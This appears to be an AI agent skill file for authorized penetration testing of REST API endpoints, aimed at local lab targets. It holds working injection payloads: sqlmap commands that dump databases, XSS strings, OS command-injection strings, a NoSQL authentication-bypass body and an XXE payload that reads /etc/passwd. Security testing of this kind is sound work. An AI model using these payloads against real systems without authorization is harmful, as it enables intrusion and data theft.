---
name: api-injection-test
description: 'Security testing of REST API endpoints for injection flaws (SQL injection, XSS, OS command injection, NoSQL injection, XXE). Use when: testing an API endpoint for injection, pentesting a REST endpoint, checking for SQLi with sqlmap, validating input handling, running an injection test report. Triggers: "injection test", "test api injection", "sqlmap", "sql injection test", "xss test", "nosql injection", "command injection", "xxe", "pentest endpoint", "test rest api security".'
---

# REST API Injection Test

Injection testing for REST API endpoints. Framework and language agnostic.

## Requirements

- Linux CLI environment. If the agent is not on Linux, stop and tell the user.
- `curl` is required. `sqlmap` and `jq` are required for the SQL injection tests.
- Check the tools before testing:

```bash
for tool in curl sqlmap jq; do command -v "$tool" || echo "missing: $tool"; done
```

## Before Running

Ask the user using the `vscode_askQuestions` tool:

1. The **API URL** of the endpoint (full URL with the query string when it has one).
2. The **HTTP method** (GET, POST, PUT, PATCH, DELETE).
3. The **request body / parameters** and which parameter to target.
4. Any **auth header or token** needed to reach the endpoint.
5. Which injection types to test (multiSelect). Run only the selected ones.
6. Confirmation that the user is authorized to test this target. Do not run any test without this confirmation.

Set the auth header once when the endpoint requires it:

```bash
auth_header="Authorization: Bearer <token>"
```

Pass it to curl with `-H "$auth_header"` and to sqlmap with `--headers="$auth_header"`.

| Code | Test |
|------|------|
| INJ-1 | SQL injection (sqlmap) |
| INJ-2 | Cross-site scripting (XSS) |
| INJ-3 | OS command injection |
| INJ-4 | NoSQL injection |
| INJ-5 | XXE (XML external entity) |

## INJ-1 — SQL Injection (sqlmap)

Use the user-provided URL and body. Replace the target and parameters.

```bash
target="http://localhost:3080/mutillidae/index.php?page=user-info.php"
sqlmap -u "$target" --data="username=test&password=test" -p username --dbs
sqlmap -u "$target" --data="username=test&password=test" -p username -D dvwa --tables
sqlmap -u "$target" --data="username=test&password=test" -p username -D dvwa -T guestbook --dump
```

- Use `-u "$target" --data="..."` for POST/PUT/PATCH, and `-u "$target"` alone for GET query parameters.
- Use `-p` to target only the parameter under test.
- Use `-D <database> --tables` and `-D <database> -T <table> --dump` after `--dbs` finds a database.
- Add `--headers="$auth_header"` to every sqlmap command when the endpoint requires auth.

## INJ-2 — Cross-site Scripting (XSS)

Send `<script>alert(1)</script>` and `"><img src=x onerror=alert(1)>` in the target parameter and check if the payload returns unescaped in the response body.

```bash
curl -s -H "$auth_header" "$target&param=%3Cscript%3Ealert(1)%3C%2Fscript%3E"
```

## INJ-3 — OS Command Injection

Send `;id`, `&& id`, `| id` and `$(id)` appended to the target parameter and look for `uid=` in the response or in the delay of a `;sleep 5` payload.

```bash
curl -s -H "$auth_header" "$target&param=;id"
```

## INJ-4 — NoSQL Injection

Send a JSON body using query operators in place of plain strings and check for auth bypass or unexpected data:

```json
{"username": {"$ne": null}, "password": {"$ne": null}}
```

```bash
curl -s --request POST "$target" -H "Content-Type: application/json" -H "$auth_header" -d '{"username": {"$ne": null}, "password": {"$ne": null}}'
```

## INJ-5 — XXE (XML External Entity)

When the endpoint accepts XML, send a DOCTYPE with an external entity reading `/etc/passwd` and check for `root:` in the response.

```bash
target="http://localhost:3080/api/login"
cat > xxe.xml <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<login><username>&xxe;</username><password>test</password></login>
EOF
curl -s --request POST "$target" -H "Content-Type: application/xml" -H "$auth_header" --data-binary @xxe.xml
```

## Report

All selected tests target the same endpoint. Show the target once, then the result table.

Target:
- **Endpoint**: `<url>`
- **Method**: `<method>`
- **Parameter**: `<parameter>`
- **Response**: `<response excerpt>`

| Test | Payload | Result |
|------|---------|--------|
| INJ-1 SQLi | `<payload>` | Vulnerable / Not vulnerable |
| INJ-2 XSS | `<payload>` | Vulnerable / Not vulnerable |
| INJ-3 Command | `<payload>` | Vulnerable / Not vulnerable |
| INJ-4 NoSQL | `<payload>` | Vulnerable / Not vulnerable |
| INJ-5 XXE | `<payload>` | Vulnerable / Not vulnerable |
